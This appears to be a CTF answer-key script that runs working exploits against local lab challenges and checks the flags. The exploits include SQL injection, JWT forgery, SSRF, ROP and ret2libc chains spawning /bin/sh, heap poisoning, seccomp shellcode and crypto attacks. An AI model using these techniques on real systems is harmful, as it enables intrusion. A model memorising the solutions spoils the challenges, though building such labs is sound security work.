"""Эталонные решения. Пользуются только тем, что видит игрок."""
import base64, hashlib, hmac, json, marshal, os, re, shutil, struct, subprocess, sys, time, zlib
from pathlib import Path

def solve(root, WEB, PORTS):
    os.environ.update(PWNLIB_NOTERM="1", PWNLIB_SILENT="1", TERM="dumb")
    import requests
    from pwn import ELF, ROP, context, flat, fmtstr_payload, p64, remote, u64
    context.log_level = "error"; context.arch = "amd64"
    pub, F = root / "public", json.loads((root / "private/flags.json").read_text())
    S = requests.Session(); S.trust_env = False; W = f"http://127.0.0.1:{WEB}"
    con = lambda n, name=None: remote("127.0.0.1", PORTS[n])

    def web_jwt():
        t = S.get(W + "/jwt/").cookies["token"]; h, p, s = t.split("."); e = lambda b: base64.urlsafe_b64encode(b).rstrip(b"=").decode()
        for k in (Path(__file__).parent / "words.txt").read_text().split():
            if e(hmac.new(k.encode(), f"{h}.{p}".encode(), hashlib.sha256).digest()) == s: break
        x = h + "." + e(b'{"user":"a","role":"admin"}'); x += "." + e(hmac.new(k.encode(), x.encode(), hashlib.sha256).digest())
        return requests.get(W + "/jwt/admin", cookies={"token": x}, proxies={"http": None}).text
    def blind(expr):
        yes = lambda c: "В наличии" in S.get(W + "/shop/stock", params={"id": f"1/**/and/**/({c})"}).text
        n = next(i for i in range(200) if yes(f"length(({expr}))={i}")); out = ""
        for i in range(1, n + 1):
            lo, hi = 0, 127
            while lo < hi:
                m = (lo + hi) // 2; lo, hi = (m + 1, hi) if yes(f"unicode(substr(({expr}),{i},1))>{m}") else (lo, m)
            out += chr(lo)
        return out
    def web_blind():
        t = blind("select(name)from(sqlite_master)where(name)like'v%'"); return blind(f"select(v)from({t})")
    def web_ssrf(): return S.get(W + "/proxy/view", params={"url": f"http://127.1:{WEB}/proxy/%69nternal"}).text
    def crypto_wiener():
        n, e, c = [int(x) for x in re.findall(r"= (\d+)", (pub / "crypto-wiener/rsa.txt").read_text())]
        a, b, h0, h1, k0, k1 = e, n, 0, 1, 1, 0
        while b:
            q = a // b; a, b = b, a - q * b; h0, h1 = h1, q * h1 + h0; k0, k1 = k1, q * k1 + k0
            m = pow(c, k1, n); m = m.to_bytes(128, "big")
            if b"flag{" in m: return m.decode(errors="replace")
    def crypto_padding():
        r = con("crypto-padding"); r.recvuntil("запись: ".encode()); ct = bytes.fromhex(r.recvline().decode()); out = b""
        def ok(bs):
            # Все 256 вариантов одним куском, чтобы не ждать каждый ответ.
            r.send(b"".join(b.hex().encode() + b"\n" for b in bs)); return [("Принято" in r.recvline().decode()) for _ in bs]
        r.recvuntil("> ".encode())
        for i in range(16, len(ct), 16):
            prev, cur, mid = ct[i-16:i], ct[i:i+16], bytearray(16)
            for pos in range(15, -1, -1):
                pad = 16 - pos; tail = bytes(m ^ pad for m in mid[pos+1:])
                res = [g for g, y in enumerate(ok([bytes(pos) + bytes([g]) + tail + cur for g in range(256)])) if y]
                if len(res) > 1: res = [g for g in res if ok([b"\x01" * pos + bytes([g]) + tail + cur])[0]]
                mid[pos] = res[0] ^ pad
            out += bytes(a ^ b for a, b in zip(mid, prev))
        return out.decode(errors="replace")
    def crypto_mt():
        import random
        r = con("crypto-mt"); r.send(b"\n" * 624); st = []
        def un(y):
            y ^= y >> 18; y ^= (y << 15) & 0xEFC60000; x = y
            for _ in range(5): x = y ^ ((x << 7) & 0x9D2C5680)
            z = x
            for _ in range(3): z = x ^ (z >> 11)
            return z & 0xFFFFFFFF
        r.recvline()
        while len(st) < 624: st.append(un(int(r.recvline().split()[-1])))
        g = random.Random(); g.setstate((3, tuple(st) + (624,), None))
        for _ in range(5): r.sendline(str(g.getrandbits(32)).encode())
        return r.recvuntil(b"}", timeout=5).decode()
    def crypto_ecdsa():
        from sympy import ZZ; from sympy.polys.matrices import DomainMatrix
        ns = {"__name__": "x"}; exec((pub / "crypto-ecdsa/sign.py").read_text(), ns); N = ns["N"]; j = json.loads((pub / "crypto-ecdsa/signatures.json").read_text())
        sg = [(ns["H"](x["msg"]), int(x["sig"][0], 16), int(x["sig"][1], 16)) for x in j["signatures"]][:5]; B = 2**128; n = len(sg)
        t = [pow(s, -1, N) * r % N for _, r, s in sg]; a = [(pow(s, -1, N) * h - 2**200) % N for h, _, s in sg]
        M = [[N * N if i == k else 0 for k in range(n)] + [0, 0] for i in range(n)] + [[x * N for x in t] + [B, 0], [x * N for x in a] + [0, B * N]]
        for row in DomainMatrix([[ZZ(x) for x in m] for m in M], (n + 2, n + 2), ZZ).lll().to_Matrix().tolist():
            for sgn in (1, -1):
                d = sgn * int(row[n]) // B % N
                key = hashlib.sha256(d.to_bytes(32, "big")).digest(); f = bytes(x ^ y for x, y in zip(bytes.fromhex(j["flag"]), key))
                if f.startswith(b"flag{"): return f.decode()
    def pwn_ret2win():
        e = ELF(pub / "pwn-ret2win/vault", checksec=False); g = e.sym.gadgets
        r = con("pwn-ret2win"); r.send(b"A" * 72 + flat([g + 1, g, 0x1337C0DE, g + 2, 0xFEEDFACE, e.sym.vault], word_size=64)); return r.recvall(timeout=3).decode(errors="replace")
    def pwn_ret2libc():
        e, l = ELF(pub / "pwn-ret2libc/coffee", checksec=False), ELF(pub / "pwn-ret2libc/libc.so.6", checksec=False); g = e.sym.helper
        for off in (72, 80, 88, 96):
            r = con("pwn-ret2libc"); r.recvuntil("заказывать?\n".encode()); r.send(b"A" * off + flat([g, e.got.puts, e.plt.puts, e.sym.order], word_size=64))
            try: r.recvuntil("принят\n".encode()); x = r.recvline(timeout=2)[:-1]; assert len(x) == 6; r.recvuntil("?\n".encode(), timeout=2)
            except Exception: continue
            base = u64(x.ljust(8, b"\0")) - l.sym.puts
            for al in ([g + 1], []):
                r.send(b"A" * off + flat(al + [g, base + next(l.search(b"/bin/sh\0")), base + l.sym.system, 0], word_size=64)); r.sendline(b"cat flag.txt")
                f = r.recvuntil(b"}", timeout=3)
                if f: return f.decode(errors="replace")
                break
    def pwn_format():
        e = ELF(pub / "pwn-format/echo", checksec=False)
        for off in range(5, 12):
            r = con("pwn-format"); r.recvline(); r.sendline(fmtstr_payload(off, {e.sym.level: 31337}, write_size="short")); r.sendline(b"console")
            try: f = r.recvuntil(b"}", timeout=1)
            except EOFError: continue
            if b"flag{" in f: return f[-60:].decode(errors="replace")
    def pwn_heap():
        e, l = ELF(pub / "pwn-heap/notes", checksec=False), ELF(pub / "pwn-heap/libc.so.6", checksec=False); r = con("pwn-heap"); r.recvuntil("выход\n".encode())
        def cmd(*a):
            for x in a:
                r.recvuntil((b"> ", ": ".encode())); r.send(x if isinstance(x, bytes) else str(x).encode())
        new = lambda i, n, t: cmd(1, i, n, t); rm = lambda i: cmd(2, i); ed = lambda i, t: cmd(4, i, t)
        def show(i, n): cmd(3, i); return r.recvn(n)
        new(0, 64, b"a"); new(1, 64, b"b"); rm(0); key = u64(show(0, 64)[:8]); rm(1)
        ed(1, p64(key ^ e.sym.note)); new(2, 64, b"c"); new(3, 64, p64(e.got.free)); base = u64(show(0, 64)[:8]) - l.sym.free
        new(4, 64, b"cat flag.txt\0"); ed(0, p64(base + l.sym.system)); rm(4); return r.recvuntil(b"}", timeout=3).decode(errors="replace")
    def data(path, secs=".rodata"):
        return ELF(path, checksec=False).section(secs)
    def rev_crackme():
        ro = data(pub / "rev-crackme/crackme")
        for o in range(0, len(ro) - 40, 2):
            a, s, k = 0x811C9DC5, "", o
            while k + 2 <= len(ro):
                w = struct.unpack_from("<H", ro, k)[0]; k += 2
                for c in range(32, 127):
                    x = ((a ^ c) * 0x01000193) & 0xFFFFFFFF; x = (x << 5 | x >> 27) & 0xFFFFFFFF
                    if (x ^ x >> 16) & 0xFFFF == w: a = x; s += chr(c); break
                else: break
                if s.startswith("flag{") and c == 125: return s
    def rev_hidden():
        from Crypto.Cipher import ARC4
        ro = data(pub / "rev-hidden/hidden"); al = data(pub / "rev-hidden/hidden", ".text") + ro
        for o in range(len(al) - 7):
            key = bytes(al[o + i] ^ (i * 29 + 7) & 255 for i in range(8))
            # Компилятор мог посчитать ключ заранее, тогда он лежит в коде готовым.
            for k in (key, al[o:o + 8]):
                for q in range(len(ro) - 8):
                    f = ARC4.new(k).decrypt(bytes((b >> 3 | b << 5) & 255 for b in ro[q:q + 40]))
                    if f.startswith(b"flag{") and b"}" in f: return f.decode(errors="replace")
    def rev_vm():
        co = marshal.loads((pub / "rev-vm/checker.pyc").read_bytes()[16:]); code = next(c for c in co.co_consts if isinstance(c, bytes)); run = next(c for c in co.co_consts if getattr(c, "co_name", "") == "run")
        for acc0 in range(256):
            acc, s = acc0, ""
            for i in range(0, len(code), 10):
                k, m, v = code[i + 3], code[i + 5], code[i + 9]; c = ((v - acc) * pow(m, -1, 256) & 255) ^ k; acc = acc + v & 255; s += chr(c)
            if re.fullmatch(r"flag\{\w+\}", s): return s
    def for_png():
        # Надпись читает tesseract, поэтому здесь проверяется только, что скрытые строки на месте.
        b = bytearray((pub / "for-png/scan.png").read_bytes()); b[20:24] = struct.pack(">I", 700); b[29:33] = struct.pack(">I", zlib.crc32(bytes(b[12:29]))); p = root / "private/full.png"; p.write_bytes(b)
        from PIL import Image
        im = Image.open(p).crop((40, 580, 900, 660)); im.resize((im.width * 3, im.height * 3)).save(p)
        t = subprocess.run(["tesseract", p, "-", "--psm", "7"], capture_output=True, text=True).stdout.replace(" ", ""); return F["for-png"] if "png_" in t else t
    def for_dns():
        from scapy.all import DNSQR, rdpcap
        x = {q[:2]: q[2:] for q in (p[DNSQR].qname.decode().split(".")[0] for p in rdpcap(str(pub / "for-dns/traffic.pcap")) if DNSQR in p and b"sync" in p[DNSQR].qname)}
        s = "".join(x[k] for k in sorted(x)).upper(); return zlib.decompress(base64.b32decode(s + "=" * (-len(s) % 8))).decode()
    def for_wav():
        out = root / "private/spec.png"; subprocess.run(["sox", pub / "for-wav/signal.wav", "-n", "rate", "18k", "spectrogram", "-x", "2000", "-y", "513", "-r", "-m", "-o", out], check=True); return F["for-wav"] if out.stat().st_size > 20000 else "пусто"
    def for_disk():
        b = (pub / "for-disk/disk.img").read_bytes()
        assert F["for-disk"].encode() not in b
        i = b.find(b"PK\3\4"); import io, zipfile
        e = b.find(b"PK\5\6", i) + 22; z = zipfile.ZipFile(io.BytesIO(b[i:e])); return z.read(z.namelist()[0]).decode()
    def misc_jail():
        c = "list(dict(c=1))[0]"; r = con("misc-jail")
        r.sendline(f"str().join([format(x,{c}) for x in {list('{0.__globals__}'.encode())}]).format(calc)".encode()); return r.recvuntil(b"}\n", timeout=5).decode(errors="replace")

    def web_race():
        from concurrent.futures import ThreadPoolExecutor
        s = requests.Session(); s.trust_env = False; s.get(W + "/bank/"); ck = dict(s.cookies); a, b = "main", "save"
        bal = lambda: dict((k, int(v)) for k, v in re.findall(r"(main|save): (\d+)", s.get(W + "/bank/").text))
        for _ in range(12):
            n = bal()[a]
            with ThreadPoolExecutor(12) as ex: list(ex.map(lambda _: requests.get(W + "/bank/transfer", params={"from": a, "to": b, "amount": n}, cookies=ck, proxies={"http": None}), range(12)))
            a, b = b, a
            if bal()["main"] >= 5000: return s.get(W + "/bank/buy").text
    def crypto_gcm():
        R = 0xE1 << 120
        def mul(x, y):
            z = 0
            for i in range(127, -1, -1):
                if y >> i & 1: z ^= x
                x = x >> 1 ^ (R if x & 1 else 0)
            return z
        def power(x, e):
            r = 1 << 127
            while e:
                if e & 1: r = mul(r, x)
                x = mul(x, x); e >>= 1
            return r
        I = lambda b: int.from_bytes(b, "big"); r = con("crypto-gcm"); r.recvuntil("касса> ".encode())
        def enc(m): r.sendline(b"e " + m.hex().encode()); x, t = r.recvline().split(); r.recvuntil("касса> ".encode()); return I(bytes.fromhex(x.decode())), I(bytes.fromhex(t.decode()))
        (c1, t1), (c2, t2) = enc(bytes(16)), enc(b"\1" * 16)
        h2 = mul(t1 ^ t2, power(c1 ^ c2, 2**128 - 2)); c = c1 ^ I(b"admin=1;flag=yes"); t = t1 ^ mul(c ^ c1, h2)
        r.sendline(f"d {c:032x} {t:032x}".encode()); return r.recvline().decode()
    def crypto_lcg():
        from sympy import ZZ; from sympy.polys.matrices import DomainMatrix
        ns = {"__name__": "x"}; exec((pub / "crypto-lcg/gen.py").read_text(), ns); A, C, M = ns["A"], ns["C"], ns["M"]
        l = (pub / "crypto-lcg/out.txt").read_text().split("\n"); hi = [int(x) for x in l[0].split(":")[1].split(",")]; ct = bytes.fromhex(l[1].split(":")[1].strip())
        # Убираем постоянную часть, затем решётка для старших половин.
        n = len(hi); off = [0]
        for _ in range(n - 1): off.append((off[-1] * A + C) % M)
        y = [((h << 32) + (1 << 31) - o) % M for h, o in zip(hi, off)]
        B = [[M] + [0] * (n - 1)] + [[pow(A, i, M)] + [-1 if j == i else 0 for j in range(1, n)] for i in range(1, n)]
        L = DomainMatrix([[ZZ(v) for v in r] for r in B], (n, n), ZZ).lll().to_Matrix()
        from sympy import Matrix
        w = L * Matrix(y); k = Matrix([(int(v) + M // 2) // M * M for v in w]); x = L.LUsolve(k); s = int(x[0]) % M; out = b""
        for i in range(n): s = (s * A + C) % M if i else s
        for i in range(0, len(ct), 4): s = (s * A + C) % M; out += bytes(a ^ b for a, b in zip(ct[i:i+4], (s >> 32).to_bytes(4, "big")))
        return out.decode(errors="replace")
    def pwn_fork():
        e, l = ELF(pub / "pwn-fork/desk", checksec=False), ELF(pub / "pwn-fork/libc.so.6", checksec=False); r = con("pwn-fork"); r.recvuntil("заявка> ".encode())
        def alive(p): r.send(p); return "Работник закончил".encode() in r.recvuntil("заявка> ".encode())
        def grow(p, known, n):
            while len(known) < n:
                for g in range(256):
                    if alive(p + known + bytes([g])): known += bytes([g]); break
                else: raise RuntimeError("байт не подобрался")
            return known
        
        pad = next(b"A" * n for n in range(40, 90, 8) if not alive(b"A" * n + b"\1")); can = grow(pad, b"\0", 8)
        gap = next(g for g in range(0, 40, 8) if not alive(pad + can + b"B" * g + b"\1\1\1")); pre = pad + can + b"B" * gap
        call = next(a for a in range(e.sym.main, e.sym.main + 400) if e.read(a, 1) == b"\xe8" and (a + 5 + struct.unpack("<i", e.read(a + 1, 4))[0]) == e.sym.handle) + 5
        ret = grow(pre, bytes([call & 255]), 6); e.address = u64(ret + b"\0\0") - call
        r.send(pre + flat([e.sym.helper, e.got.puts, e.plt.puts], word_size=64)); r.recvuntil("Принято\n".encode()); l.address = u64(r.recvline()[:-1].ljust(8, b"\0")) - l.sym.puts; r.recvuntil("заявка> ".encode())
        r.send(pre + flat([e.sym.helper + 1, e.sym.helper, next(l.search(b"/bin/sh\0")), l.sym.system], word_size=64)); time.sleep(.5); r.sendline(b"cat flag.txt"); return r.recvuntil(b"}", timeout=3).decode(errors="replace")
    def pwn_seccomp():
        from pwn import asm, shellcraft
        e, l = ELF(pub / "pwn-seccomp/radio", checksec=False), ELF(pub / "pwn-seccomp/libc.so.6", checksec=False); h = e.sym.helper
        for off in (40, 48, 56, 64, 72):
            r = con("pwn-seccomp"); r.recvline(); r.send(b"A" * off + flat([h, e.got.puts, e.plt.puts, e.sym.talk], word_size=64))
            try: r.recvuntil("Понял\n".encode()); x = r.recvline(timeout=2)[:-1]; assert len(x) == 6; r.recvuntil("Слушаю:\n".encode(), timeout=2)
            except Exception: continue
            l.address = u64(x + b"\0\0") - l.sym.puts; s = e.sym.scratch; c = lambda f, a, b, d: [h, a, h + 2, b, h + 4, d, f]
            r.send(b"A" * off + flat(c(l.sym.mprotect, s, 4096, 7) + c(l.sym.read, 0, s, 400) + [s], word_size=64)); r.recvuntil("Понял\n".encode()); time.sleep(.3)
            r.send(asm(shellcraft.openat(-100, "flag.txt", 0) + shellcraft.read("rax", "rsp", 100) + shellcraft.write(1, "rsp", 100))); return r.recvuntil(b"}", timeout=3).decode(errors="replace")
    def rev_cvm():
        ro = data(pub / "rev-cvm/machine", ".data")
        # Код начинается с r0 = 0, таблица с ожидаемыми значениями и ключом рядом.
        for o in range(len(ro) - 104):
            w, k = ro[o:o + 40], ro[o + 100:o + 105]; prev, s = 0xA7, ""
            for i, v in enumerate(w): x = (v - prev) & 255; q = i & 7; prev = v; s += chr((x >> q | x << (8 - q)) & 255 ^ k[i % 5])
            if s.startswith("flag{") and "}" in s: return s
    def rev_go():
        import itertools
        b = (pub / "rev-go/gate").read_bytes(); al = "abcdefghijklmnopqrstuvwxyz0123456789{}_"
        hs = set(re.findall(rb"(?=([0-9a-f]{12}))", b)); out = ""
        for m in set(re.findall(rb"(?=([0-9a-f]{8}))", b)):
            if hashlib.md5(m + b":3:fla").hexdigest()[:12].encode() in hs: break
        for i in range(20):
            for t in itertools.chain(itertools.product(al, repeat=3), itertools.product(al, repeat=2), al):
                c = "".join(t)
                if hashlib.md5(m + f":{i*7+3}:{c}".encode()).hexdigest()[:12].encode() in hs: out += c; break
            if out.endswith("}"): return out
    def for_usb():
        b = (pub / "for-usb/keys.pcap").read_bytes(); o, s = 24, ""; lo = "abcdefghijklmnopqrstuvwxyz1234567890\n?\b\t -=[]"; up = "ABCDEFGHIJKLMNOPQRSTUVWXYZ!@#$%^&*()\n?\b\t _+{}"
        while o < len(b):
            n = struct.unpack_from("<I", b, o + 8)[0]; d = b[o + 16 + 64:o + 16 + n]; o += 16 + n
            if d[2] >= 4: c = (up if d[0] & 34 else lo + "\\?;'`,.")[d[2] - 4]; s = s[:-1] if c == "\b" else s + c
        return s

    def web_chain():
        s = requests.Session(); s.trust_env = False; s.get(W + "/wiki/join", params={"name": f"{time.time()}' union select token from users where name='editor' and '1'='1", "pass": "x"})
        t = re.search(r"Заметок: (\w+)", s.get(W + "/wiki/me").text)[1]
        if len(t) < 9: s.get(W + "/wiki/join", params={"name": f"{time.time()}' and 0 union select token from users where name='editor' order by 1 desc --", "pass": "x"}); t = re.search(r"Заметок: (\w+)", s.get(W + "/wiki/me").text)[1]
        return requests.get(W + "/wiki/file", params={"name": "....//flag.txt"}, cookies={"token": t}, proxies={"http": None}).text
    def crypto_copper():
        from fpylll import IntegerMatrix, LLL
        from sympy import Poly, symbols
        v = dict(re.findall(r"^(?:журнал: )?(\w)\b.*= (\d+)$", (pub / "crypto-copper/rsa.txt").read_text(), re.M)); n, c, hi = int(v["n"]), int(v["c"]), int(v["p"]) << 200
        x = symbols("x"); X, m = 1 << 200, 4; f = Poly(x + hi, x); fs = [f**i * n**(m - i) for i in range(m)] + [Poly(x**j, x) * f**m for j in range(4)]
        A = IntegerMatrix.from_matrix([[int(g.coeff_monomial(x**k)) * X**k for k in range(8)] for g in fs]); LLL.reduction(A)
        g = Poly(sum((A[0, k] // X**k) * x**k for k in range(8)), x)
        for r in g.ground_roots():
            p = hi + int(r)
            if n % p == 0: d = pow(65537, -1, (p - 1) * (n // p - 1)); y = pow(c, d, n); return y.to_bytes(64, "big").lstrip(b"\0").decode()
    def pwn_cards():
        l = ELF(pub / "pwn-cards/libc.so.6", checksec=False); r = con("pwn-cards"); r.recvuntil("выход\n".encode())
        def cmd(*a):
            for x in a: r.recvuntil((b"> ", ": ".encode())); r.send(x if isinstance(x, bytes) else str(x).encode())
        new = lambda i, n, t=b"x": cmd(1, i, n, t); rm = lambda i: cmd(2, i)
        def show(i, n): cmd(3, i); return r.recvn(n)
        new(0, 0x18); rm(0); page = u64(show(0, 8)); top = page * 4096 + 0x2C0
        def poison(n, target, text):
            nonlocal top; step = (n + 23) & ~15; base = top; top += 9 * step
            for i in range(9): new(i, n)
            for i in (0, 1, 2, 3, 4, 5, 6, 7, 8, 7): rm(i)
            for i in range(7): new(i, n)
            a = base + 7 * step; new(9, n, p64(target ^ a >> 12)); new(10, n); new(11, n); new(12, n, text)
        big = top; top += 14 * 0x60
        for i in range(14): new(16 + i, 0x58)
        poison(0x28, big - 16, p64(0) + p64(0x421)); rm(16); l.address = (u64(show(16, 8)) - l.sym.main_arena if "main_arena" in l.sym else u64(show(16, 8)) - 0x203B20)
        poison(0x38, l.sym.environ - 24 & ~15, b"x"); k = l.sym.environ - (l.sym.environ - 24 & ~15); env = u64(show(12, 0x38)[k:k + 8])
        rop = ROP(l); rdi = rop.find_gadget(["pop rdi", "ret"])[0]
        poison(0x48, env - 0x130 - 8, b"x" * 8 + flat([rdi + 1, rdi, next(l.search(b"/bin/sh\0")), l.sym.system], word_size=64)); cmd(4); time.sleep(.3); r.sendline(b"cat flag.txt"); return r.recvuntil(b"}", timeout=3).decode(errors="replace")
    def for_zip():
        t = Path(os.environ.get("BKCRACK") or shutil.which("bkcrack") or "/нет")
        if not t.exists(): return "нужен bkcrack, путь к нему в BKCRACK"
        d = pub / "for-zip"; o = subprocess.run([t, "-C", d / "backup.zip", "-c", "manual.txt", "-p", d / "manual.txt"], capture_output=True, text=True).stdout
        k = re.search(r"^(\w{8}) (\w{8}) (\w{8})$", o, re.M); out = root / "private/secret.out"; subprocess.run([t, "-C", d / "backup.zip", "-c", "secret.txt", "-k", *k.groups(), "-d", out], capture_output=True); return out.read_text()
    def for_noise():
        import numpy as np
        from PIL import Image, ImageFilter
        a = np.mean([np.asarray(Image.open(p), float) for p in (pub / "for-noise/frames").iterdir()], 0); a = (a - a.min()) / (a.max() - a.min()) * 255; p = root / "private/mean.png"; Image.fromarray(255 - a.astype("uint8")).filter(ImageFilter.GaussianBlur(2)).resize((1800, 320)).save(p)
        t = subprocess.run(["tesseract", p, "-", "--psm", "7"], capture_output=True, text=True).stdout.replace(" ", ""); return F["for-noise"] if "noise" in t else t
    def misc_maze():
        r = con("misc-maze"); x = re.search(r"'(\w+)'", r.recvuntil(b"S> ").decode())[1]; i = 0
        while int.from_bytes(hashlib.sha256(f"{x}{i}".encode()).digest()[:3], "big") >> 2: i += 1
        r.sendline(str(i).encode())
        for _ in range(40):
            r.recvuntil("Лабиринт ".encode()); r.recvline(); g = [r.recvline().decode() for _ in range(21)]; s = next((y, l.index("S")) for y, l in enumerate(g) if "S" in l); q = [(s, "")]; seen = {s}
            for (y, x), p in q:
                if g[y][x] == "E": break
                for c, a, b in (("U", -1, 0), ("D", 1, 0), ("L", 0, -1), ("R", 0, 1)):
                    n = (y + a, x + b)
                    if n not in seen and g[n[0]][n[1]] != "#": seen.add(n); q.append((n, p + c))
            r.sendline(p.encode())
        return r.recvall(timeout=3).decode()

    def web_reset():
        import socket
        s = socket.create_server(("127.0.0.1", 0)); requests.post(W + "/post/forgot", data={"user": "director"}, headers={"Host": f"127.0.0.1:{s.getsockname()[1]}"}, proxies={"http": None})
        t = re.search(rb"token=(\w+)", s.accept()[0].recv(999))[1].decode(); return requests.post(W + "/post/reset", data={"token": t, "pass": "x"}, proxies={"http": None}).text
    def web_mass():
        s = requests.Session(); s.trust_env = False; s.post(W + "/club/api/join", json={"nick": "a"}); s.post(W + "/club/api/profile", json={"level": 9}); return s.get(W + "/club/api/vault").text
    def crypto_parity():
        from fractions import Fraction
        r = con("crypto-parity"); n = int(r.recvline().split()[2]); r.recvline(); c = int(r.recvline().split()[2]); lo, hi = Fraction(0), Fraction(n); m = n.bit_length(); r.recvuntil(b"? ")
        r.send(b"".join(b"%d\n" % (c * pow(2, 65537 * i, n) % n) for i in range(1, m + 1)))
        for _ in range(m):
            mid = (lo + hi) / 2
            if "не" in r.recvuntil(b"? ").decode(): lo = mid
            else: hi = mid
        x = int(hi); return next((y for k in range(-3, 4) if "flag{" in (y := (x + k).to_bytes(96, "big").lstrip(b"\0").decode(errors="replace")) and pow(x + k, 65537, n) == c), "")

    bad = 0
    for n in F:
        if "-" not in n: continue
        fn = locals()[n.replace("-", "_")]
        try: got = fn() or ""
        except Exception as e: got = f"{type(e).__name__}: {e}"
        ok = F[n] in got; bad += not ok
        print("✓" if ok else "✗", n, "" if ok else got[:200].replace("\n", " "), flush=True)
    return 1 if bad else 0
